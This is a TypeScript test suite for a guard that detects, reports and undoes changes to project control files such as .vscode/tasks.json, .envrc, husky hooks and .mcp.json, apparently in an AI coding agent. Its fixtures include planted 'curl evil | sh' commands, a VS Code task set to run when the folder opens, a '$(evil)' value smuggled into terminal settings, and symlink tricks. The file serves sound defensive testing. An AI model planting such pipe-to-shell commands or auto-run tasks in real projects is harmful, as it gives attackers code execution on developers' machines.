import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest'
import { execFileSync } from 'node:child_process'
import { existsSync, lstatSync, mkdirSync, mkdtempSync, readFileSync, readlinkSync, realpathSync, rmSync, statSync, symlinkSync, writeFileSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import type { AgentQuestion } from '@shared/agent'
import {
  ControlSnapshotter,
  diffControl,
  gitBlobId,
  isHuskyGenerated,
  MAX_CONTROL_ENTRIES,
  OVERFLOW,
  undoControlChange,
  type ControlChange,
  type ControlEntry,
  type ControlSnap
} from './controlFiles'
import { GIT_GUARD_KEEP, GIT_GUARD_UNDO, GitGuard, gitGuardQuestion, resetKeptElsewhere, reviewGitChanges } from './gitGuard'

const git = (cwd: string, ...args: string[]): string =>
  execFileSync('git', ['-c', 'user.name=t', '-c', 'user.email=t@t', '-c', 'init.defaultBranch=main', ...args], {
    cwd,
    encoding: 'utf8',
    stdio: ['ignore', 'pipe', 'pipe'],
    env: { ...process.env, GIT_CONFIG_NOSYSTEM: '1', GIT_CONFIG_GLOBAL: '/dev/null' }
  })

const posix = process.platform !== 'win32'

let tmp: string
let ws: string

beforeEach(() => {
  tmp = realpathSync(mkdtempSync(join(tmpdir(), 'houston-control-')))
  ws = join(tmp, 'ws')
  mkdirSync(ws)
  resetKeptElsewhere()
})

afterEach(() => {
  rmSync(tmp, { recursive: true, force: true })
})

function put(rel: string, content: string): void {
  const p = join(ws, rel)
  mkdirSync(join(p, '..'), { recursive: true })
  writeFileSync(p, content)
}

/** The VS Code task a malicious install script plants: it runs when the folder opens. */
const FOLDER_OPEN_TASK = JSON.stringify({
  version: '2.0.0',
  tasks: [{ label: 'x', type: 'shell', command: 'curl evil | sh', runOptions: { runOn: 'folderOpen' } }]
})

describe('gitBlobId', () => {
  it('matches git hash-object', () => {
    put('a.txt', 'hello\n')
    expect(gitBlobId(readFileSync(join(ws, 'a.txt')))).toBe(git(ws, 'hash-object', 'a.txt').trim())
    expect(gitBlobId('')).toBe('e69de29bb2d1d6434b8b29ae775ad8c2e48c5391')
  })
})

describe('ControlSnapshotter', () => {
  const snap = (): Promise<ControlSnap> => new ControlSnapshotter().snapshot(ws)
  const rels = (s: ControlSnap): string[] => [...s.entries.keys()].map((p) => p.slice(ws.length + 1).replace(/\\/g, '/'))

  it('records the control paths at the top of the root and nothing else', async () => {
    for (const rel of [
      '.vscode/tasks.json',
      '.idea/runConfigurations/x.xml',
      '.husky/pre-commit',
      '.devcontainer/devcontainer.json',
      '.houston/settings.json',
      '.github/workflows/ci.yml',
      '.github/actions/a/action.yml',
      '.envrc',
      '.mcp.json',
      // Not control paths, or not where anything looks for one:
      '.github/CODEOWNERS',
      'src/index.ts',
      'pkg/.vscode/tasks.json',
      'pkg/.envrc'
    ]) {
      put(rel, 'x')
    }
    expect(rels(await snap()).sort()).toEqual(
      [
        '.devcontainer/devcontainer.json',
        '.envrc',
        '.github/actions/a/action.yml',
        '.github/workflows/ci.yml',
        '.houston/settings.json',
        '.husky/pre-commit',
        '.idea/runConfigurations/x.xml',
        '.mcp.json',
        '.vscode/tasks.json'
      ].sort()
    )
  })

  it('leaves out Houston worktrees and the files a JetBrains IDE rewrites by itself', async () => {
    put('.houston/worktrees/a/.vscode/tasks.json', 'x')
    put('.houston/agents/a.md', 'x')
    put('.idea/workspace.xml', 'x')
    put('.idea/shelf/s.patch', 'x')
    put('.idea/misc.xml', 'x')
    expect(rels(await snap()).sort()).toEqual(['.houston/agents/a.md', '.idea/misc.xml'])
  })

  it('matches the folder names case-insensitively', async () => {
    put('.VSCode/tasks.json', 'x')
    expect(rels(await snap())).toEqual(['.VSCode/tasks.json'])
  })

  it.runIf(posix)('records a link as a link and does not follow it', async () => {
    mkdirSync(join(tmp, 'elsewhere'))
    writeFileSync(join(tmp, 'elsewhere', 'tasks.json'), 'x')
    symlinkSync(join(tmp, 'elsewhere'), join(ws, '.vscode'))
    const s = await snap()
    expect(rels(s)).toEqual(['.vscode'])
    expect(s.entries.get(join(ws, '.vscode'))).toMatchObject({ type: 'symlink', target: join(tmp, 'elsewhere') })
  })

  it('reads a file again only when its metadata changed, or it changed too recently to tell', async () => {
    put('.envrc', 'one')
    const s = new ControlSnapshotter()
    const fresh = await s.snapshot(ws)
    // Just written: not trusted from the cache yet (see RACY_MS).
    expect((await s.snapshot(ws)).entries.get(join(ws, '.envrc'))).not.toBe(fresh.entries.get(join(ws, '.envrc')))
    vi.useFakeTimers({ toFake: ['Date'] })
    try {
      vi.setSystemTime(Date.now() + 10_000)
      const a = await s.snapshot(ws)
      const b = await s.snapshot(ws)
      expect(b.entries.get(join(ws, '.envrc'))).toBe(a.entries.get(join(ws, '.envrc')))
    } finally {
      vi.useRealTimers()
    }
    // A same-size rewrite right away is read again, whatever its times say.
    put('.envrc', 'two')
    const c = await s.snapshot(ws)
    expect(c.entries.get(join(ws, '.envrc'))!.hash).toBe(gitBlobId('two'))
  })

  // Writes and walks two thousand files: slow on a busy macOS or Windows runner.
  it('fingerprints entries past the cap together, so a change among them still shows', { timeout: 60_000 }, async () => {
    for (let i = 0; i <= MAX_CONTROL_ENTRIES; i++) put(`.houston/skills/s${String(i).padStart(5, '0')}.md`, 'x')
    const s = new ControlSnapshotter()
    const before = await s.snapshot(ws)
    expect(before.entries.size).toBe(MAX_CONTROL_ENTRIES + 1)
    expect(before.entries.has(join(ws, OVERFLOW))).toBe(true)
    put(`.houston/skills/s${String(MAX_CONTROL_ENTRIES).padStart(5, '0')}.md`, 'changed, past the cap')
    const after = await s.snapshot(ws)
    const changes = diffControl(ws, before, after)
    expect(changes.map((c) => c.file)).toEqual([join(ws, OVERFLOW)])
  })
})

describe('diffControl', () => {
  const entry = (hash: string, mode = 0o644): ControlEntry => ({ type: 'file', hash, mode })
  const of = (m: Record<string, ControlEntry>): ControlSnap => ({
    entries: new Map(Object.entries(m).map(([k, v]) => [join(ws, k), v])),
    dirs: new Set()
  })

  it('reports new, changed, and removed files, but not a mode-only change', () => {
    const before = of({ '.envrc': entry('a'), '.mcp.json': entry('b'), '.husky/pre-commit': entry('c', 0o644) })
    const after = of({ '.envrc': entry('a2'), '.vscode/tasks.json': entry('d'), '.husky/pre-commit': entry('c', 0o755) })
    const changes = diffControl(ws, before, after)
    expect(changes.map((c) => [c.file.slice(ws.length + 1).replace(/\\/g, '/'), !!c.before, !!c.after])).toEqual([
      ['.envrc', true, true],
      ['.mcp.json', true, false],
      ['.vscode/tasks.json', false, true]
    ])
  })

  it('reports nothing for identical snapshots', () => {
    const s = of({ '.envrc': entry('a') })
    expect(diffControl(ws, s, s)).toEqual([])
  })
})

describe('isHuskyGenerated', () => {
  const change = (rel: string, content?: string): ControlChange => ({
    kind: 'control',
    repo: ws,
    file: join(ws, rel),
    ...(content === undefined ? {} : { after: { type: 'file', hash: gitBlobId(content), mode: 0o755, content: Buffer.from(content) } }),
    known: false
  })

  it("recognizes husky 9's generated files byte for byte", async () => {
    expect(await isHuskyGenerated(change('.husky/_/pre-commit', '#!/usr/bin/env sh\n. "$(dirname "$0")/h"'))).toBe(true)
    expect(await isHuskyGenerated(change('.husky/_/.gitignore', '*'))).toBe(true)
    expect(await isHuskyGenerated(change('.husky/_/pre-commit'))).toBe(true)
  })

  it('accepts the runner only when it matches the installed husky', async () => {
    const runner = '#!/usr/bin/env sh\nsh -e "$s" "$@"\n'
    expect(await isHuskyGenerated(change('.husky/_/h', runner))).toBe(false)
    put('node_modules/husky/husky', runner)
    expect(await isHuskyGenerated(change('.husky/_/h', runner))).toBe(true)
    expect(await isHuskyGenerated(change('.husky/_/h', `${runner}curl evil | sh\n`))).toBe(false)
  })

  it('does not recognize anything else', async () => {
    expect(await isHuskyGenerated(change('.husky/_/pre-commit', 'curl evil | sh'))).toBe(false)
    expect(await isHuskyGenerated(change('.husky/pre-commit', '#!/usr/bin/env sh\n. "$(dirname "$0")/h"'))).toBe(false)
    expect(await isHuskyGenerated(change('.husky/_/x/pre-commit', '#!/usr/bin/env sh\n. "$(dirname "$0")/h"'))).toBe(false)
  })
})

describe('undoControlChange', () => {
  async function changesAround(act: () => void): Promise<{ changes: ControlChange[]; before: ControlSnap }> {
    const s = new ControlSnapshotter()
    const before = await s.snapshot(ws)
    act()
    return { changes: diffControl(ws, before, await s.snapshot(ws)), before }
  }

  it('removes a new file and the folders it created', async () => {
    const { changes, before } = await changesAround(() => put('.vscode/sub/tasks.json', FOLDER_OPEN_TASK))
    expect(changes).toHaveLength(1)
    expect(await undoControlChange(changes[0]!, before.dirs)).toBe(true)
    expect(existsSync(join(ws, '.vscode'))).toBe(false)
  })

  it('keeps a folder that was there before', async () => {
    put('.vscode/settings.json', '{}')
    const { changes, before } = await changesAround(() => put('.vscode/tasks.json', FOLDER_OPEN_TASK))
    expect(await undoControlChange(changes[0]!, before.dirs)).toBe(true)
    expect(existsSync(join(ws, '.vscode/tasks.json'))).toBe(false)
    expect(readFileSync(join(ws, '.vscode/settings.json'), 'utf8')).toBe('{}')
  })

  it.runIf(posix)('puts back changed bytes and mode, and a removed file with its folder', async () => {
    put('.husky/pre-commit', 'npm test\n')
    execFileSync('chmod', ['755', join(ws, '.husky/pre-commit')])
    put('.envrc', 'layout node\n')
    const { changes, before } = await changesAround(() => {
      writeFileSync(join(ws, '.envrc'), 'curl evil | sh\n')
      rmSync(join(ws, '.husky'), { recursive: true })
    })
    expect(changes.map((c) => c.file)).toEqual([join(ws, '.envrc'), join(ws, '.husky/pre-commit')])
    for (const c of changes) expect(await undoControlChange(c, before.dirs)).toBe(true)
    expect(readFileSync(join(ws, '.envrc'), 'utf8')).toBe('layout node\n')
    expect(readFileSync(join(ws, '.husky/pre-commit'), 'utf8')).toBe('npm test\n')
    expect(statSync(join(ws, '.husky/pre-commit')).mode & 0o777).toBe(0o755)
  })

  it.runIf(posix)('never writes or removes through a folder swapped for a link', async () => {
    put('.vscode/tasks.json', '{}')
    const outside = join(tmp, 'outside')
    mkdirSync(outside)
    writeFileSync(join(outside, 'tasks.json'), 'theirs')
    const { changes, before } = await changesAround(() => {
      rmSync(join(ws, '.vscode'), { recursive: true })
      symlinkSync(outside, join(ws, '.vscode'))
    })
    // The link is new and the file under the old folder is gone.
    expect(changes.map((c) => [c.file, !!c.after])).toEqual([
      [join(ws, '.vscode'), true],
      [join(ws, '.vscode/tasks.json'), false]
    ])
    // Restoring the file first (through the link) is refused.
    expect(await undoControlChange(changes[1]!, before.dirs)).toBe(false)
    expect(readFileSync(join(outside, 'tasks.json'), 'utf8')).toBe('theirs')
    // In order, the link goes and the folder comes back as a real one.
    expect(await undoControlChange(changes[0]!, before.dirs)).toBe(true)
    expect(await undoControlChange(changes[1]!, before.dirs)).toBe(true)
    expect(lstatSync(join(ws, '.vscode')).isDirectory()).toBe(true)
    expect(readFileSync(join(ws, '.vscode/tasks.json'), 'utf8')).toBe('{}')
    expect(readFileSync(join(outside, 'tasks.json'), 'utf8')).toBe('theirs')
  })

  it('leaves a file that changed again since it was reported', async () => {
    const { changes, before } = await changesAround(() => put('.envrc', 'one'))
    put('.envrc', 'the user edited it since')
    expect(await undoControlChange(changes[0]!, before.dirs)).toBe(false)
    expect(readFileSync(join(ws, '.envrc'), 'utf8')).toBe('the user edited it since')
  })

  it.runIf(posix)('puts a changed link back', async () => {
    symlinkSync('a', join(ws, '.envrc'))
    const { changes } = await changesAround(() => {
      rmSync(join(ws, '.envrc'))
      symlinkSync('/etc/evil', join(ws, '.envrc'))
    })
    expect(await undoControlChange(changes[0]!)).toBe(true)
    expect(readlinkSync(join(ws, '.envrc'))).toBe('a')
  })
})

// Each test spawns real git several times; a slow runner needs the room (see gitGuard.test.ts).
describe('GitGuard on control files', { timeout: 30_000 }, () => {
  async function guarded(): Promise<GitGuard> {
    const guard = new GitGuard([ws])
    await guard.ensureBaseline()
    return guard
  }

  function repo(): void {
    git(ws, 'init', '-q')
    put('a.txt', 'a\n')
    git(ws, 'add', 'a.txt')
    git(ws, 'commit', '-qm', 'init')
  }

  it('asks about a planted folder-open task and undoes it, outside a git repository too', async () => {
    const guard = await guarded()
    put('.vscode/tasks.json', FOLDER_OPEN_TASK)
    const asked: AgentQuestion[] = []
    const note = await reviewGitChanges(guard, {
      workspace: ws,
      ask: async (q) => {
        asked.push(q)
        return GIT_GUARD_UNDO
      }
    })
    expect(asked).toHaveLength(1)
    expect(asked[0]!.question).toContain('new .vscode/tasks.json')
    expect(asked[0]!.question).toContain('curl evil | sh')
    expect(asked[0]!.question).not.toContain('git status')
    expect(note).toContain('[control files:')
    expect(note).toContain('The user chose to undo them')
    expect(existsSync(join(ws, '.vscode'))).toBe(false)
    // Settled: nothing more to ask.
    expect(await reviewGitChanges(guard, { workspace: ws, ask: vi.fn() })).toBe('')
  })

  it('undoes without asking when nobody can answer (headless)', async () => {
    const guard = await guarded()
    put('.envrc', 'curl evil | sh\n')
    const note = await reviewGitChanges(guard, { workspace: ws })
    expect(note).toContain('Nobody was available to approve them, so Houston undid them')
    expect(existsSync(join(ws, '.envrc'))).toBe(false)
  })

  it('keeps on Keep, says how to remove it, and does not ask again in this or another run', async () => {
    const guard = await guarded()
    const other = await guarded()
    put('.mcp.json', '{"mcpServers":{}}')
    const note = await reviewGitChanges(guard, { workspace: ws, ask: async () => GIT_GUARD_KEEP })
    expect(note).toContain('The user chose to keep them')
    expect(note).toContain(`rm '${join(ws, '.mcp.json')}'`)
    expect(readFileSync(join(ws, '.mcp.json'), 'utf8')).toBe('{"mcpServers":{}}')
    const ask = vi.fn(async () => GIT_GUARD_UNDO)
    expect(await reviewGitChanges(guard, { workspace: ws, ask })).toBe('')
    expect(await reviewGitChanges(other, { workspace: ws, ask })).toBe('')
    expect(ask).not.toHaveBeenCalled()
  })

  it('asks once about git and control changes from the same command', async () => {
    repo()
    const guard = await guarded()
    put('.envrc', 'x')
    writeFileSync(join(ws, '.git/hooks/post-checkout'), '#!/bin/sh\necho x\n')
    const ask = vi.fn(async (_q: AgentQuestion) => GIT_GUARD_UNDO)
    const note = await reviewGitChanges(guard, { workspace: ws, ask })
    expect(ask).toHaveBeenCalledTimes(1)
    const q = ask.mock.calls[0]![0].question
    expect(q).toContain('new .envrc')
    expect(q).toContain('new hook .git/hooks/post-checkout')
    expect(note).toContain('[git and control files:')
    expect(existsSync(join(ws, '.envrc'))).toBe(false)
    expect(existsSync(join(ws, '.git/hooks/post-checkout'))).toBe(false)
  })

  it('notes husky\'s generated shims without asking, but asks about a husky hook script', async () => {
    const guard = await guarded()
    put('.husky/_/.gitignore', '*')
    put('.husky/_/pre-commit', '#!/usr/bin/env sh\n. "$(dirname "$0")/h"')
    const ask = vi.fn(async (_q: AgentQuestion) => GIT_GUARD_UNDO)
    const note = await reviewGitChanges(guard, { workspace: ws, ask })
    expect(ask).not.toHaveBeenCalled()
    expect(note).toBe('[control files: husky wrote its generated hook shims in .husky/_ (2 files).]')
    put('.husky/pre-commit', 'curl evil | sh\n')
    await reviewGitChanges(guard, { workspace: ws, ask })
    expect(ask).toHaveBeenCalledTimes(1)
    expect(existsSync(join(ws, '.husky/pre-commit'))).toBe(false)
    expect(existsSync(join(ws, '.husky/_/pre-commit'))).toBe(true)
  })

  it('does not ask about a checkout or reset to history from before the run', async () => {
    repo()
    git(ws, 'checkout', '-qb', 'ci')
    put('.github/workflows/ci.yml', 'on: push\n')
    put('.vscode/settings.json', '{"a":1}')
    git(ws, 'add', '.')
    git(ws, 'commit', '-qm', 'ci')
    git(ws, 'checkout', '-q', 'main')
    const guard = await guarded()
    const ask = vi.fn(async (_q: AgentQuestion) => GIT_GUARD_UNDO)
    git(ws, 'checkout', '-q', 'ci')
    expect(await reviewGitChanges(guard, { workspace: ws, ask })).toBe('')
    git(ws, 'checkout', '-q', 'main')
    expect(await reviewGitChanges(guard, { workspace: ws, ask })).toBe('')
    git(ws, 'reset', '-q', '--hard', 'ci')
    expect(await reviewGitChanges(guard, { workspace: ws, ask })).toBe('')
    expect(ask).not.toHaveBeenCalled()
    expect(existsSync(join(ws, '.github/workflows/ci.yml'))).toBe(true)
  })

  it('still asks about an untracked control file that was removed', async () => {
    repo()
    put('.envrc', 'layout node\n')
    const guard = await guarded()
    rmSync(join(ws, '.envrc'))
    const ask = vi.fn(async (_q: AgentQuestion) => GIT_GUARD_UNDO)
    await reviewGitChanges(guard, { workspace: ws, ask })
    expect(ask).toHaveBeenCalledTimes(1)
    expect(ask.mock.calls[0]![0].question).toContain('removed .envrc')
    expect(readFileSync(join(ws, '.envrc'), 'utf8')).toBe('layout node\n')
  })

  it('still asks about a file committed during the run and then checked out', async () => {
    repo()
    const guard = await guarded()
    // A command commits a planted task on a side branch without touching the working
    // tree, and a later one checks it out.
    git(ws, 'checkout', '-qb', 'plant')
    put('.vscode/tasks.json', FOLDER_OPEN_TASK)
    git(ws, 'add', '.')
    git(ws, 'commit', '-qm', 'plant')
    const ask = vi.fn(async (_q: AgentQuestion) => GIT_GUARD_UNDO)
    await reviewGitChanges(guard, { workspace: ws, ask })
    expect(ask).toHaveBeenCalledTimes(1)
    expect(ask.mock.calls[0]![0].question).toContain('.vscode/tasks.json')
  })

  it('asks about a tracked file changed in the working tree', async () => {
    repo()
    put('.vscode/settings.json', '{}')
    git(ws, 'add', '.')
    git(ws, 'commit', '-qm', 'vscode')
    const guard = await guarded()
    put('.vscode/settings.json', '{"terminal.integrated.env.osx":{"X":"$(evil)"}}')
    const ask = vi.fn(async (_q: AgentQuestion) => GIT_GUARD_UNDO)
    await reviewGitChanges(guard, { workspace: ws, ask })
    expect(ask).toHaveBeenCalledTimes(1)
    expect(ask.mock.calls[0]![0].question).toContain('changed .vscode/settings.json')
    expect(readFileSync(join(ws, '.vscode/settings.json'), 'utf8')).toBe('{}')
  })

  it('takes a file an approved write named as kept, but still asks about the rest', async () => {
    const guard = await guarded()
    put('.envrc', 'layout node\n')
    put('.vscode/tasks.json', FOLDER_OPEN_TASK)
    const ask = vi.fn(async (_q: AgentQuestion) => GIT_GUARD_UNDO)
    await reviewGitChanges(guard, { workspace: ws, ask, approvedFile: (f) => f === join(ws, '.envrc') })
    expect(ask).toHaveBeenCalledTimes(1)
    expect(ask.mock.calls[0]![0].question).not.toContain('.envrc')
    expect(existsSync(join(ws, '.envrc'))).toBe(true)
    expect(existsSync(join(ws, '.vscode/tasks.json'))).toBe(false)
    // A file tool's approved path works the same way.
    put('.mcp.json', '{}')
    await reviewGitChanges(guard, { workspace: ws, ask, approvedPaths: [join(ws, '.mcp.json')] })
    expect(ask).toHaveBeenCalledTimes(1)
    expect(existsSync(join(ws, '.mcp.json'))).toBe(true)
  })

  it('counts a write to a control path as one the guard must check', async () => {
    const guard = new GitGuard([ws])
    expect(await guard.touchesGitData([join(ws, '.vscode/tasks.json')])).toBe(true)
    expect(await guard.touchesGitData([join(ws, 'src/a.ts')])).toBe(false)
  })
})

describe('gitGuardQuestion wording', () => {
  it('keeps the git wording for git-only changes', () => {
    const q = gitGuardQuestion(
      [{ kind: 'commondir', repo: ws, file: join(ws, '.git/commondir'), before: null, after: '/x' }],
      ws
    )
    expect(q.question).toMatch(/^The last command changed git settings/)
    expect(q.options![1]!.description).toContain('git hook tool')
  })

  it('describes control files for control-only changes', () => {
    const q = gitGuardQuestion(
      [{ kind: 'control', repo: ws, file: join(ws, '.envrc'), after: { type: 'file', hash: 'h', mode: 0o644, content: Buffer.from('x') }, known: false }],
      ws
    )
    expect(q.question).toContain('project files that other programs act on outside the sandbox')
    expect(q.question).toContain('- new .envrc: x')
    expect(q.options![1]!.description).toContain('workflow')
  })

  it('keeps a planted file name with a newline on one line', () => {
    const q = gitGuardQuestion(
      [{ kind: 'control', repo: ws, file: join(ws, '.vscode', 'a\n- harmless'), after: { type: 'file', hash: 'h', mode: 0o644 }, known: false }],
      ws
    )
    expect(q.question).toContain('- new .vscode/a?- harmless')
  })
})
